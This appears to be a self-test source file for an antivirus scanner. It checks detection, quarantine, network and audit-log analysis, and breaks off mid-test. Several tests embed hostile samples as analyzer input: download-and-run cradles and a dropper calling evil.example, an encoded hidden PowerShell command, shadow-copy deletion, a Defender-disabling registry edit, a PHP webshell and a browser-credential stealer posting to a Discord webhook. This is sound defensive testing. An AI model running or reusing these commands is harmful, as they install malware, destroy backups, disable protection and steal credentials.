using System.IO.Compression;
using System.Reflection;
using System.Text;
using AditCleaner.Core;
using AditCleaner.Core.Abstractions;
using AditCleaner.Core.Audit;
using AditCleaner.Core.Detection;
using AditCleaner.Core.Hashing;
using AditCleaner.Core.Models;
using AditCleaner.Core.Platform;
using AditCleaner.Core.Quarantine;
using AditCleaner.Core.Scanning;
using AditCleaner.Core.Scripts;
using AditCleaner.Core.Scheduling;
using AditCleaner.Core.Updates;
using AditCleaner.Core.Protection;
using AditCleaner.Core.Monitoring;
using System.Net;
using System.Net.Http;
using AditCleaner.Licensing;
using AditCleaner.Core.Settings;
using AditCleaner.Data;
using Org.BouncyCastle.Crypto.Generators;
using Org.BouncyCastle.Crypto.Parameters;
using Org.BouncyCastle.Crypto.Signers;
using Org.BouncyCastle.Security;

// ---------------------------------------------------------------------------------------------
// Adit Cleaner self-test. Uses only harmless samples: the EICAR test string (assembled at
// runtime so this source file is not itself flagged) and inert text that matches rule patterns.
// Nothing here is ever executed.
// ---------------------------------------------------------------------------------------------

var tests = new List<(string Name, Func<Task> Body)>();
void Test(string name, Func<Task> body) => tests.Add((name, body));
void TestSync(string name, Action body) => tests.Add((name, () => { body(); return Task.CompletedTask; }));

string work = Path.Combine(Path.GetTempPath(), "adit-selftest-" + Guid.NewGuid().ToString("N")[..8]);
Directory.CreateDirectory(work);

var sigDb = SignatureDatabase.LoadFromFile(Path.Combine(AppContext.BaseDirectory, "rules", "signatures.json"));
var detectors = DetectionPipeline.CreateDefault(sigDb);
var analyzer = new ScriptAnalyzer();
byte[] Eicar() => Convert.FromBase64String("WDVPIVAlQEFQWzRcUFpYNTQoUF4pN0NDKTd9JEVJQ0FSLVNUQU5EQVJELUFOVElWSVJVUy1URVNULUZJTEUhJEgrSCo=");

ScanEngine Engine(params string[] roots) =>
    new(detectors, secondOpinion: null, rootProvider: _ => roots.Select(r => new ScanRoot(r)).ToList());

async Task<List<FileScanResult>> ScanOne(string path)
{
    var (d, _) = await Engine().ScanSingleFileAsync(path, new ScanRequest { Mode = ScanMode.Custom, ConfirmWithDefender = false });
    return d;
}

string Write(string name, string text) { var p = Path.Combine(work, name); File.WriteAllText(p, text); return p; }
string WriteBytes(string name, byte[] b) { var p = Path.Combine(work, name); File.WriteAllBytes(p, b); return p; }

// ================================ Signatures ================================

Test("EICAR exact file is detected by SHA-256 hash → Malicious", async () =>
{
    var r = await ScanOne(WriteBytes("eicar.com", Eicar()));
    Assert(r.Count == 1, "one detection");
    Assert(r[0].Verdict == Verdict.Malicious, "verdict malicious");
    Assert(r[0].Findings.Any(f => f.Source == DetectionSource.Hash), "hash source");
    Assert(r[0].Sha256 == "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f", "sha256 recorded");
});

Test("EICAR with trailing CRLF is detected by content signature", async () =>
{
    var r = await ScanOne(WriteBytes("eicar2.txt", [.. Eicar(), 13, 10]));
    Assert(r.Single().Findings.Any(f => f.Source == DetectionSource.ContentSignature && f.RuleId == "SIG-EICAR-001"), "content sig");
});

Test("EICAR string embedded inside a large file is NOT matched (signature offset/size limits)", async () =>
{
    var data = Encoding.ASCII.GetBytes(new string('a', 500)).Concat(Eicar()).ToArray();
    var r = await ScanOne(WriteBytes("notes.txt", data));
    Assert(!r.Any(x => x.Verdict == Verdict.Malicious), "no malicious verdict");
});

Test("EICAR inside a ZIP is found as an archive entry", async () =>
{
    var zip = Path.Combine(work, "pack.zip");
    using (var z = ZipFile.Open(zip, ZipArchiveMode.Create))
    {
        using (var s = z.CreateEntry("readme.txt").Open()) s.Write("hello"u8);
        using (var s = z.CreateEntry("sub/eicar.com").Open()) s.Write(Eicar());
    }
    var r = await ScanOne(zip);
    var hit = r.SingleOrDefault(x => x.Path.EndsWith("!/sub/eicar.com"));
    Assert(hit is not null && hit.Verdict == Verdict.Malicious && hit.IsArchiveEntry, "archive entry malicious");
});

TestSync("Signature DB rejects malformed hash entries", () =>
{
    var bad = """{"format":1,"hashes":[{"sha256":"xyz","name":"bad"}]}""";
    Throws<InvalidDataException>(() => SignatureDatabase.Load(new MemoryStream(Encoding.UTF8.GetBytes(bad))));
});

// ================================ Scripts ================================

TestSync("Benign admin PowerShell script → Clean", () =>
{
    var a = analyzer.AnalyzeText("""
        # Inventory script
        $items = Get-ChildItem -Path C:\Reports -Filter *.csv
        foreach ($i in $items) { Write-Host $i.Name $i.Length }
        Get-Service | Where-Object Status -eq 'Running' | Export-Csv services.csv
        """, ScriptLanguage.PowerShell);
    Assert(a.Findings.Count == 0 && a.Verdict == Verdict.Clean, $"expected clean, got {Describe(a)}");
});

TestSync("Installer-style script that only downloads → Informational, not Suspicious (false-positive control)", () =>
{
    var a = analyzer.AnalyzeText("Invoke-WebRequest -Uri https://example.com/tool.zip -OutFile tool.zip\nExpand-Archive tool.zip", ScriptLanguage.PowerShell);
    Assert(a.Verdict == Verdict.Informational, $"expected informational, got {Describe(a)}");
});

TestSync("PowerShell download cradle → Suspicious, combo rule, correct line number", () =>
{
    var a = analyzer.AnalyzeText("Write-Host 'x'\n\nIEX (New-Object Net.WebClient).DownloadString('http://evil.example/p.ps1')", ScriptLanguage.PowerShell);
    var combo = a.Findings.SingleOrDefault(f => f.RuleId == "COMBO-DL-EXEC");
    Assert(combo is not null, "combo found");
    Assert(combo!.Line == 3, $"line 3, got {combo.Line}");
    Assert(a.Verdict == Verdict.Suspicious && a.Risk >= RiskLevel.High, Describe(a));
    Assert(a.FlaggedLines.Contains(3), "flagged line");
});

TestSync("EncodedCommand payload is decoded (UTF-16LE) and re-analyzed without execution", () =>
{
    string inner = "IEX (New-Object Net.WebClient).DownloadString('http://evil.example/a')";
    string b64 = Convert.ToBase64String(Encoding.Unicode.GetBytes(inner));
    var a = analyzer.AnalyzeText($"powershell.exe -NoP -W Hidden -enc {b64}", ScriptLanguage.Batch);
    Assert(a.Findings.Any(f => f.RuleId == "PS-ENC-001"), "enc rule");
    Assert(a.Findings.Any(f => f.RuleId == "B64-CODE"), "decoded payload");
    Assert(a.Findings.Any(f => f.RuleId == "COMBO-DL-EXEC" && f.Title.Contains("Base64")), "nested combo");
    Assert(a.Findings.Any(f => f.RuleId == "PS-HIDDEN-001"), "hidden window");
});

TestSync("VBScript dropper (XMLHTTP + ADODB.Stream + Run) → Suspicious", () =>
{
    var a = analyzer.AnalyzeText("""
        Set x = CreateObject("MSXML2.XMLHTTP")
        x.Open "GET", "http://evil.example/a.exe", False
        x.Send
        Set s = CreateObject("ADODB.Stream")
        s.Type = 1 : s.Open : s.Write x.responseBody
        s.SaveToFile "C:\Users\Public\a.exe", 2
        CreateObject("WScript.Shell").Run "C:\Users\Public\a.exe", 0
        """, ScriptLanguage.VBScript);
    Assert(a.Verdict == Verdict.Suspicious, Describe(a));
    Assert(a.Findings.Any(f => f.RuleId == "COMBO-DL-EXEC"), "combo");
});

TestSync("Batch deleting shadow copies → Critical", () =>
{
    var a = analyzer.AnalyzeText("@echo off\r\nvssadmin delete shadows /all /quiet\r\nbcdedit /set {default} recoveryenabled No", ScriptLanguage.Batch);
    Assert(a.Risk == RiskLevel.Critical && a.Verdict == Verdict.Suspicious, Describe(a));
    Assert(a.Findings.Any(f => f.RuleId == "RANSOM-VSS" && f.Line == 2), "vss on line 2");
});

TestSync("Batch disabling Defender via registry → Critical", () =>
{
    var a = analyzer.AnalyzeText(@"reg add ""HKLM\SOFTWARE\Policies\Microsoft\Windows Defender"" /v DisableAntiSpyware /t REG_DWORD /d 1 /f", ScriptLanguage.Batch);
    Assert(a.Findings.Any(f => f.RuleId == "AV-DISABLE-REG" && f.Risk == RiskLevel.Critical), Describe(a));
});

TestSync("Read-only schtasks /query is not flagged", () =>
{
    var a = analyzer.AnalyzeText("schtasks /query /fo LIST", ScriptLanguage.Batch);
    Assert(a.Findings.Count == 0, Describe(a));
});

TestSync("PHP webshell → Critical", () =>
{
    var a = analyzer.AnalyzeText("<?php if(isset($_GET['c'])) { system($_GET['c']); } ?>", ScriptLanguage.Php);
    Assert(a.Findings.Any(f => f.RuleId == "PHP-WEBSHELL-INPUT" && f.Risk == RiskLevel.Critical), Describe(a));
});

TestSync("Python exec(base64.b64decode(...)) → High obfuscation", () =>
{
    var a = analyzer.AnalyzeText("import base64\nexec(base64.b64decode('cHJpbnQoMSk='))", ScriptLanguage.Python);
    Assert(a.Findings.Any(f => f.RuleId == "PY-EXEC-DECODE" && f.Line == 2), Describe(a));
});

TestSync("Infostealer pattern (browser Login Data + Discord webhook) → Critical combo", () =>
{
    var a = analyzer.AnalyzeText("""
        p = os.getenv('LOCALAPPDATA') + r'\Google\Chrome\User Data\Default\Login Data'
        requests.post('https://discord.com/api/webhooks/123456/abcdef', files={'f': open(p,'rb')})
        """, ScriptLanguage.Python);
    Assert(a.Findings.Any(f => f.RuleId == "COMBO-STEAL-EXFIL"), Describe(a));
});

TestSync("Backtick-obfuscated PowerShell keyword is flagged", () =>
{
    var a = analyzer.AnalyzeText("I`n`v`o`k`e-Expression $x", ScriptLanguage.PowerShell);
    Assert(a.Findings.Any(f => f.RuleId == "OBF-TICKS"), Describe(a));
});

TestSync("Script text decoding handles UTF-16LE with BOM", () =>
{
    var bytes = new byte[] { 0xFF, 0xFE }.Concat(Encoding.Unicode.GetBytes("vssadmin delete shadows /all")).ToArray();
    var a = analyzer.Analyze(bytes, ScriptLanguage.Batch);
    Assert(a.Findings.Any(f => f.RuleId == "RANSOM-VSS"), Describe(a));
});

// ================================ Heuristics ================================

Test("Double extension 'invoice.pdf.exe' with MZ header → Suspicious", async () =>
{
    var mz = new byte[256]; mz[0] = (byte)'M'; mz[1] = (byte)'Z';
    var r = await ScanOne(WriteBytes("invoice.pdf.exe", mz));
    Assert(r.Single().Findings.Any(f => f.RuleId == "H-NAME-DOUBLEEXT"), "double ext");
    Assert(r.Single().Verdict == Verdict.Suspicious, $"verdict {r.Single().Verdict}");
});

Test("Malformed PE is only Informational (heuristics never say Malicious)", async () =>
{
    var mz = new byte[256]; mz[0] = (byte)'M'; mz[1] = (byte)'Z';
    var r = await ScanOne(WriteBytes("tool.exe", mz));
    Assert(r.Single().Verdict == Verdict.Informational, $"verdict {r.Single().Verdict}");
});

Test("A real, well-formed PE (this test's own Core DLL) is not Suspicious", async () =>
{
    string dll = typeof(ScanEngine).Assembly.Location;
    var pe = PeFile.TryParse(File.ReadAllBytes(dll));
    Assert(pe is not null && pe.Sections.Count >= 2, "parsed sections");
    var r = await ScanOne(dll);
    Assert(r.All(x => x.Verdict < Verdict.Suspicious), string.Join(", ", r.SelectMany(x => x.Findings).Select(f => f.RuleId)));
});

Test("PDF with /OpenAction + /JavaScript (hex-escaped name) → Medium", async () =>
{
    var r = await ScanOne(Write("doc.pdf", "%PDF-1.7\n1 0 obj << /Type /Catalog /OpenAction 2 0 R >> endobj\n2 0 obj << /S /J#61vaScript /JS (app.alert(1)) >> endobj\n%%EOF"));
    Assert(r.Single().Findings.Any(f => f.RuleId == "H-PDF-JS" && f.Risk == RiskLevel.Medium), "pdf js");
});

Test("Shortcut (.lnk) launching hidden PowerShell is flagged and its command analyzed", async () =>
{
    var lnk = new List<byte> { 0x4C, 0, 0, 0 };
    lnk.AddRange(new byte[0x4C - 4]);
    lnk.AddRange(Encoding.Unicode.GetBytes("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"));
    lnk.AddRange(new byte[] { 0, 0 });
    lnk.AddRange(Encoding.Unicode.GetBytes("-w hidden -c IEX (iwr http://evil.example/x)"));
    var r = await ScanOne(WriteBytes("Invoice.lnk", lnk.ToArray()));
    var f = r.Single().Findings;
    Assert(f.Any(x => x.RuleId == "H-LNK-CMD"), "lnk cmd");
    Assert(f.Any(x => x.RuleId == "COMBO-DL-EXEC"), "analyzed command");
});

// ================================ Archives ================================

Test("Zip bomb entry (extreme compression ratio) is skipped, not decompressed", async () =>
{
    var zip = Path.Combine(work, "bomb.zip");
    using (var z = ZipFile.Open(zip, ZipArchiveMode.Create))
    using (var s = z.CreateEntry("zeros.bin", CompressionLevel.SmallestSize).Open())
    {
        var block = new byte[1024 * 1024];
        for (int i = 0; i < 50; i++) s.Write(block);
    }
    var (_, skipped) = await Engine().ScanSingleFileAsync(zip, new ScanRequest { Mode = ScanMode.Custom, ConfirmWithDefender = false });
    Assert(skipped.Any(s => s.Reason == SkipReason.ArchiveLimitExceeded), "bomb skipped");
});

Test("Encrypted ZIP entries are reported as skipped", async () =>
{
    var zip = Path.Combine(work, "enc.zip");
    using (var z = ZipFile.Open(zip, ZipArchiveMode.Create))
    using (var s = z.CreateEntry("secret.js", CompressionLevel.NoCompression).Open()) s.Write("var a = 1;"u8);
    var b = File.ReadAllBytes(zip);
    // Set general-purpose bit 0 ("encrypted") in local and central headers.
    for (int i = 0; i + 8 < b.Length; i++)
    {
        if (b[i] == 'P' && b[i + 1] == 'K' && b[i + 2] == 3 && b[i + 3] == 4) b[i + 6] |= 1;
        if (b[i] == 'P' && b[i + 1] == 'K' && b[i + 2] == 1 && b[i + 3] == 2) b[i + 8] |= 1;
    }
    File.WriteAllBytes(zip, b);
    var (_, skipped) = await Engine().ScanSingleFileAsync(zip, new ScanRequest { Mode = ScanMode.Custom, ConfirmWithDefender = false });
    Assert(skipped.Any(s => s.Reason == SkipReason.EncryptedArchiveEntry), string.Join(";", skipped));
});

Test("Nested archives beyond depth limit are reported; path-traversal names never touch disk", async () =>
{
    byte[] Wrap(byte[] inner, string name)
    {
        using var ms = new MemoryStream();
        using (var z = new ZipArchive(ms, ZipArchiveMode.Create, true))
        using (var s = z.CreateEntry(name).Open()) s.Write(inner);
        return ms.ToArray();
    }
    var payload = Wrap(Eicar(), "../../escaped-eicar.com");
    for (int i = 0; i < 4; i++) payload = Wrap(payload, $"level{i}.zip");
    var zip = WriteBytes("nested.zip", payload);
    var (_, skipped) = await Engine().ScanSingleFileAsync(zip, new ScanRequest { Mode = ScanMode.Custom, ConfirmWithDefender = false });
    Assert(skipped.Any(s => s.Reason == SkipReason.ArchiveLimitExceeded && s.Detail!.Contains("bersarang")), "depth limit");
    Assert(!File.Exists(Path.GetFullPath(Path.Combine(work, "..", "..", "escaped-eicar.com"))), "nothing extracted");
});

Test("RAR/7z are honestly reported as not inspected", async () =>
{
    var (_, skipped) = await Engine().ScanSingleFileAsync(Write("x.7z", "7z fake"), new ScanRequest { Mode = ScanMode.Custom, ConfirmWithDefender = false });
    Assert(skipped.Any(s => s.Reason == SkipReason.UnsupportedArchiveFormat), "unsupported");
});

// ================================ Engine ================================

Test("Full engine run over a folder: counts, coverage, and files are not modified", async () =>
{
    var dir = Path.Combine(work, "tree");
    Directory.CreateDirectory(Path.Combine(dir, "a", "b"));
    File.WriteAllText(Path.Combine(dir, "a", "ok.ps1"), "Get-Date");
    File.WriteAllText(Path.Combine(dir, "a", "b", "bad.bat"), "vssadmin delete shadows /all /quiet");
    File.WriteAllBytes(Path.Combine(dir, "eicar.com"), Eicar());
    File.WriteAllText(Path.Combine(dir, "photo.jpg"), "not really a jpg");
    var before = Directory.GetFiles(dir, "*", SearchOption.AllDirectories).ToDictionary(f => f, f => FileHasher.Sha256Hex(File.ReadAllBytes(f)));

    var progressCount = 0;
    var session = await Engine(dir).RunAsync(new ScanRequest { Mode = ScanMode.Custom, ConfirmWithDefender = false },
        new Progress<ScanProgress>(_ => Interlocked.Increment(ref progressCount)));

    Assert(session.Status == ScanStatus.Completed, session.Error ?? "");
    Assert(session.FilesInspected == 4, $"inspected {session.FilesInspected}");
    Assert(session.ThreatCount == 2, $"threats {session.ThreatCount}");
    Assert(session.CoverageStatement.Contains("2 temuan"), session.CoverageStatement);
    foreach (var (f, h) in before) Assert(FileHasher.Sha256Hex(File.ReadAllBytes(f)) == h, "file unchanged: " + f);
});

Test("Cancellation stops the scan and the coverage statement says so", async () =>
{
    using var cts = new CancellationTokenSource();
    cts.Cancel();
    var s = await Engine(work).RunAsync(new ScanRequest { Mode = ScanMode.Custom }, ct: cts.Token);
    Assert(s.Status == ScanStatus.Cancelled && s.CoverageStatement.Contains("dibatalkan"), s.CoverageStatement);
});

// ================================ Quarantine ================================

Test("Quarantine → original removed, stored data not plain; restore → identical bytes and timestamps", async () =>
{
    var qdir = Path.Combine(work, "AditCleaner.Quarantine");
    var qm = new QuarantineManager(qdir, new PlainKeyProtector());
    var path = WriteBytes("victim.com", Eicar());
    var stamp = new DateTime(2024, 5, 6, 7, 8, 9, DateTimeKind.Utc);
    File.SetLastWriteTimeUtc(path, stamp);
    var det = (await ScanOne(path)).Single();

    var rec = qm.QuarantineFile(path, det);
    Assert(!File.Exists(path), "original removed");
    Assert(qm.VerifyRecord(rec), "record signature valid");
    var stored = Directory.GetFiles(qdir, "*.adq").Single();
    Assert(File.ReadAllBytes(stored).AsSpan().IndexOf(Eicar()) < 0, "stored data is obfuscated");
    Assert(qm.List().Count == 1, "listed");

    var restored = qm.Restore(rec.Id);
    Assert(restored == path, "restored to original path");
    Assert(File.ReadAllBytes(path).SequenceEqual(Eicar()), "bytes identical");
    Assert(File.GetLastWriteTimeUtc(path) == stamp, "timestamp preserved");
    Assert(qm.List().Count == 0, "removed from list");
});

Test("Tampered quarantine record is refused on restore", async () =>
{
    var qdir = Path.Combine(work, "q2");
    var qm = new QuarantineManager(qdir, new PlainKeyProtector());
    var path = WriteBytes("victim2.com", Eicar());
    var rec = qm.QuarantineFile(path, (await ScanOne(path)).Single());
    var meta = Directory.GetFiles(qdir, "*.adqm").Single();
    File.WriteAllText(meta, File.ReadAllText(meta).Replace("victim2.com", "evil-target.com"));
    Throws<QuarantineException>(() => qm.Restore(rec.Id));
    Assert(!File.Exists(path), "nothing restored");
});

Test("Restore never overwrites an existing file by default", async () =>
{
    var qm = new QuarantineManager(Path.Combine(work, "q3"), new PlainKeyProtector());
    var path = WriteBytes("dup.com", Eicar());
    var rec = qm.QuarantineFile(path, (await ScanOne(path)).Single());
    File.WriteAllText(path, "new file with same name");
    var restored = qm.Restore(rec.Id);
    Assert(restored != path && restored.Contains("(restored)"), restored);
    Assert(File.ReadAllText(path) == "new file with same name", "existing kept");
});

Test("Permanent delete removes quarantined data", async () =>
{
    var qdir = Path.Combine(work, "q4");
    var qm = new QuarantineManager(qdir, new PlainKeyProtector());
    var path = WriteBytes("gone.com", Eicar());
    var rec = qm.QuarantineFile(path, (await ScanOne(path)).Single());
    qm.DeletePermanently(rec.Id);
    Assert(!Directory.GetFiles(qdir, "*.adq*").Any(), "no data left");
});

// ================================ Scores / misc ================================

TestSync("Security score: healthy machine scores high; disabled AV and threats score low; unknowns are counted", () =>
{
    var good = SecurityScore.Compute(new(true, true, true, 1, 0, 0, 2));
    var bad = SecurityScore.Compute(new(false, false, false, 30, 3, 2, null));
    var unknown = SecurityScore.Compute(new(null, null, null, null, 0, 0, 1));
    Assert(good.Score >= 85 && good.Level == RiskLevel.None, $"good {good.Score}");
    Assert(bad.Score < 30 && bad.Level == RiskLevel.Critical, $"bad {bad.Score}");
    Assert(unknown.UnknownInputs == 4, $"unknown {unknown.UnknownInputs}");
});

TestSync("Autorun command-line parsing", () =>
{
    Assert(WindowsPlatform.ExtractExecutable("\"C:\\Program Files\\A B\\x.exe\" /min") == "C:\\Program Files\\A B\\x.exe", "quoted");
    Assert(WindowsPlatform.ExtractExecutable("C:\\Tools\\y.exe -silent") == "C:\\Tools\\y.exe", "unquoted");
});

TestSync("Every built-in script rule compiles and has metadata", () =>
{
    foreach (var r in ScriptRules.All)
    {
        _ = r.Regex.IsMatch("probe");
        Assert(!string.IsNullOrWhiteSpace(r.Title) && !string.IsNullOrWhiteSpace(r.Explanation), r.Id);
    }
    Assert(ScriptRules.All.Select(r => r.Id).Distinct().Count() == ScriptRules.All.Count, "unique ids");
});

TestSync("File logger writes JSON lines and rotates", () =>
{
    var dir = Path.Combine(work, "logs");
    using (var log = new AditCleaner.Core.Logging.FileLogger(dir, maxBytes: 2000, keep: 2))
        for (int i = 0; i < 100; i++) log.Info("line", new { i });
    Assert(File.Exists(Path.Combine(dir, "adit-cleaner.log.1")), "rotated");
    Assert(!File.Exists(Path.Combine(dir, "adit-cleaner.log.4")), "old pruned");
});

// ================================ Network analyzer ================================

NetConnection Conn(string proc, string? path, string remote, int rport, string state = "Established", string proto = "TCP",
    string local = "192.168.1.10", int lport = 50000, SignatureStatus sig = SignatureStatus.Signed, int pid = 1234) => new()
{
    Protocol = proto, LocalAddress = System.Net.IPAddress.Parse(local), LocalPort = lport,
    RemoteAddress = remote == "" ? null : System.Net.IPAddress.Parse(remote), RemotePort = remote == "" ? null : rport,
    State = state, Pid = pid, ProcessName = proc, ExecutablePath = path, Signature = sig,
};

TestSync("IP classification: private, loopback, CGNAT, IPv6 ULA and mapped addresses", () =>
{
    bool Ext(string s) => IpClassifier.IsExternal(System.Net.IPAddress.Parse(s));
    Assert(!Ext("10.1.2.3") && !Ext("172.20.0.1") && !Ext("192.168.0.1") && !Ext("100.64.1.1") && !Ext("169.254.1.1"), "private v4");
    Assert(!Ext("127.0.0.1") && !Ext("0.0.0.0") && !Ext("224.0.0.251") && !Ext("255.255.255.255"), "special v4");
    Assert(!Ext("::1") && !Ext("fe80::1") && !Ext("fd00::5") && !Ext("::ffff:192.168.1.1"), "v6 local");
    Assert(Ext("8.8.8.8") && Ext("2606:4700::1111") && Ext("::ffff:8.8.8.8"), "external");
});

TestSync("Normal browser connection to the internet is not flagged", () =>
{
    var a = NetworkAnalyzer.AssessConnections([Conn("chrome", @"C:\Program Files\Google\Chrome\Application\chrome.exe", "142.250.4.100", 443)], @"C:\Windows");
    Assert(a.Single().Risk == RiskLevel.None, a.Single().ReasonText);
});

TestSync("PowerShell connected to an internet address → High", () =>
{
    var a = NetworkAnalyzer.AssessConnections([Conn("powershell", @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "45.33.32.156", 443)], @"C:\Windows");
    Assert(a.Single().Risk == RiskLevel.High, a.Single().ReasonText);
});

TestSync("Unsigned program from Temp talking to port 4444 → flagged with several reasons", () =>
{
    var a = NetworkAnalyzer.AssessConnections([Conn("svch0st", @"C:\Users\a\AppData\Local\Temp\svch0st.exe", "45.33.32.156", 4444, sig: SignatureStatus.Unsigned)], @"C:\Windows").Single();
    Assert(a.Risk >= RiskLevel.Medium && a.Reasons.Count >= 3, a.ReasonText);
    var ind = NetworkAnalyzer.SummarizeConnections([a]);
    Assert(ind.Count == a.Reasons.Count && ind.All(i => i.Evidence.Any(e => e.Contains("4444"))), "summary evidence");
});

TestSync("Remote-access tool and listening RDP/backdoor ports are reported", () =>
{
    var a = NetworkAnalyzer.AssessConnections(
    [
        Conn("AnyDesk.exe", @"C:\Program Files (x86)\AnyDesk\AnyDesk.exe", "195.181.174.1", 443),
        Conn("svchost", @"C:\Windows\System32\svchost.exe", "", 0, state: "Listen", local: "0.0.0.0", lport: 3389),
        Conn("evil", @"C:\Users\Public\evil.exe", "", 0, state: "Listen", local: "0.0.0.0", lport: 31337),
        Conn("svchost", @"C:\Windows\System32\svchost.exe", "", 0, state: "Listen", local: "0.0.0.0", lport: 135),
    ], @"C:\Windows");
    Assert(a[0].Risk == RiskLevel.Medium && a[0].ReasonText.Contains("AnyDesk"), a[0].ReasonText);
    Assert(a[1].Risk == RiskLevel.Medium, "rdp");
    Assert(a[2].Risk == RiskLevel.High, a[2].ReasonText);
    Assert(a[3].Risk == RiskLevel.None, "rpc normal");
});

TestSync("Network configuration: proxy, unknown DNS, hosts hijack and ARP spoofing", () =>
{
    var adapters = new List<AdapterInfo>
    {
        new("Wi-Fi", "Intel Wi-Fi", "Wireless80211", "Up", "AA-BB-CC-00-11-22", ["192.168.1.10"], ["192.168.1.1"], ["192.168.1.1", "203.0.113.53"], 0, 0),
    };
    var arp = new List<ArpEntry>
    {
        new(System.Net.IPAddress.Parse("192.168.1.1"), "11-22-33-44-55-66", "Dynamic"),
        new(System.Net.IPAddress.Parse("192.168.1.77"), "11-22-33-44-55-66", "Dynamic"),
        new(System.Net.IPAddress.Parse("192.168.1.255"), "FF-FF-FF-FF-FF-FF", "Static"),
    };
    var hosts = "# comment\n127.0.0.1 localhost\n0.0.0.0 www.malwarebytes.com\n10.0.0.5 myserver.lan\n";
    var snap = new NetworkSnapshot([], adapters, new ProxySettings(true, "127.0.0.1:8888", null, null), hosts, arp);
    var ind = NetworkAnalyzer.AnalyzeConfiguration(snap);
    Assert(ind.Any(i => i.Id == "NET-PROXY" && i.Evidence.Any(e => e.Contains("127.0.0.1"))), "proxy");
    Assert(ind.Any(i => i.Id == "NET-DNS" && i.Evidence.Single().Contains("203.0.113.53")), "dns");
    Assert(ind.Any(i => i.Id == "NET-HOSTS-HIJACK" && i.Risk == RiskLevel.High), "hosts");
    Assert(ind.Any(i => i.Id == "NET-ARP-SPOOF" && i.Evidence.Any(e => e.Contains("192.168.1.77"))), "arp");
});

TestSync("Clean network configuration produces no indicators", () =>
{
    var adapters = new List<AdapterInfo> { new("Ethernet", "NIC", "Ethernet", "Up", "AA-BB-CC-00-11-22", ["192.168.1.10"], ["192.168.1.1"], ["192.168.1.1", "1.1.1.1"], 0, 0) };
    var arp = new List<ArpEntry> { new(System.Net.IPAddress.Parse("192.168.1.1"), "11-22-33-44-55-66", "Dynamic"), new(System.Net.IPAddress.Parse("192.168.1.20"), "77-22-33-44-55-66", "Dynamic") };
    var ind = NetworkAnalyzer.AnalyzeConfiguration(new NetworkSnapshot([], adapters, new ProxySettings(false, null, null, null), "127.0.0.1 localhost\n::1 localhost", arp));
    Assert(ind.Count == 0, string.Join(", ", ind.Select(i => i.Id)));
});

// ================================ Security audit analyzer ================================

var auditor = new SecurityAuditAnalyzer();
var t0 = new DateTimeOffset(2026, 12, 20, 10, 0, 0, TimeSpan.FromHours(7));

TestSync("Burst of failed logons → brute-force indicator; a few failures → low", () =>
{
    var burst = Enumerable.Range(0, 12).Select(k => new LogonEvent(4625, t0.AddMinutes(k * 3), "admin", "PC", 3, "192.168.1.50", "X")).ToList();
    var r = auditor.Analyze(new AuditInputs { Logons = burst });
    Assert(r.Any(i => i.Id == "LOGON-BRUTEFORCE" && i.Risk == RiskLevel.High), string.Join(",", r.Select(i => i.Id)));

    var few = Enumerable.Range(0, 3).Select(k => new LogonEvent(4625, t0.AddHours(k * 5), "me", "PC", 2, null, null)).ToList();
    var r2 = auditor.Analyze(new AuditInputs { Logons = few });
    Assert(!r2.Any(i => i.Risk >= RiskLevel.Medium), string.Join(",", r2.Select(i => $"{i.Id}:{i.Risk}")));
});

TestSync("Failed and successful logons from public IPs → High", () =>
{
    var r = auditor.Analyze(new AuditInputs
    {
        Logons =
        [
            new LogonEvent(4625, t0, "administrator", null, 10, "45.33.32.156", null),
            new LogonEvent(4624, t0.AddMinutes(5), "budi", "PC", 10, "45.33.32.156", null),
        ],
    });
    Assert(r.Any(i => i.Id == "LOGON-FAIL-EXTERNAL") && r.Any(i => i.Id == "LOGON-OK-EXTERNAL" && i.Risk == RiskLevel.High), string.Join(",", r.Select(i => i.Id)));
});

TestSync("Account events: new account, added to Administrators, log cleared", () =>
{
    var d = (string k, string v) => new Dictionary<string, string> { [k] = v };
    var r = auditor.Analyze(new AuditInputs
    {
        Events =
        [
            new SecurityEvent(4720, "Security", t0, "", new Dictionary<string, string> { ["Target"] = "support$", ["Actor"] = "SYSTEM" }),
            new SecurityEvent(4732, "Security", t0, "", new Dictionary<string, string> { ["Member"] = "S-1-5-21-1-1001", ["Group"] = "Administrators", ["GroupSid"] = "S-1-5-32-544", ["Actor"] = "SYSTEM" }),
            new SecurityEvent(1102, "Security", t0, "Audit log cleared", d("Actor", "x")),
        ],
    });
    Assert(r.Any(i => i.Id == "ACCT-CREATED") && r.Any(i => i.Id == "ACCT-ADMIN-ADDED" && i.Risk == RiskLevel.High) && r.Any(i => i.Id == "LOG-CLEARED"), string.Join(",", r.Select(i => i.Id)));
});

TestSync("Accounts: built-in admin/guest enabled, admin without password", () =>
{
    var r = auditor.Analyze(new AuditInputs
    {
        Accounts =
        [
            new LocalAccount("Administrator", "S-1-5-21-9-500", true, true, true),
            new LocalAccount("Guest", "S-1-5-21-9-501", true, false, false),
            new LocalAccount("budi", "S-1-5-21-9-1001", true, false, true),
            new LocalAccount("old", "S-1-5-21-9-1002", false, false, true),
        ],
    });
    Assert(r.Any(i => i.Id == "ACCT-BUILTIN-ADMIN") && r.Any(i => i.Id == "ACCT-GUEST"), "builtin");
    Assert(r.Any(i => i.Id == "ACCT-NOPASS" && i.Title.Contains("budi") && i.Risk == RiskLevel.High), "nopass admin");
    Assert(!r.Any(i => i.Title.Contains("'old'")), "disabled ignored");
});

TestSync("Remote access: RDP without NLA and remote tools", () =>
{
    var r = auditor.Analyze(new AuditInputs
    {
        RemoteAccess = new RemoteAccessConfig(true, false, 3389, true),
        InstalledRemoteTools = ["AnyDesk"],
        RunningRemoteTools = ["AnyDesk"],
    });
    Assert(r.Any(i => i.Id == "RDP-NO-NLA" && i.Risk == RiskLevel.High) && r.Any(i => i.Id == "RA-ON") && r.Any(i => i.Id == "REMOTE-TOOLS" && i.Risk == RiskLevel.Medium), string.Join(",", r.Select(i => i.Id)));
});

TestSync("Persistence: malicious service/task/run key flagged; normal ones not", () =>
{
    var r = auditor.Analyze(new AuditInputs
    {
        Services =
        [
            new ServiceEntry("Updater", "Updater", @"C:\Users\Public\upd.exe", 2, false),
            new ServiceEntry("Spooler", "Print Spooler", @"C:\Windows\System32\spoolsv.exe", 2, false),
            new ServiceEntry("VendorSvc", "Vendor", @"C:\Program Files\Vendor App\svc.exe -k", 2, false),
        ],
        Tasks =
        [
